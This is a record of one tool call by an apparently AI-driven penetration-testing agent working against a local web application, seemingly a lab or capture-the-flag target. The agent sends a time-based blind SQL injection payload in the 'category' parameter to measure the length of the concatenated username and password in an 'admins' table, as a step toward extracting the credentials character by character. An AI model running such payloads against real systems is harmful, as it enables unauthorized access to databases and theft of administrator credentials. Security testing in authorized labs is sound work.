# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用时间盲注提取admins表第一条记录长度，为逐字符提取做准备

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 若延迟\u003e9s则长度\u003e=30，否则根据延迟推算长度","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND IF((SELECT LENGTH(CONCAT(username,0x3a,password)) FROM admins LIMIT 1)\u003e30,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"用时间盲注提取admins表第一条记录长度，为逐字符提取做准备","identifier":"sqli_time_blind_extract_admins_len","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

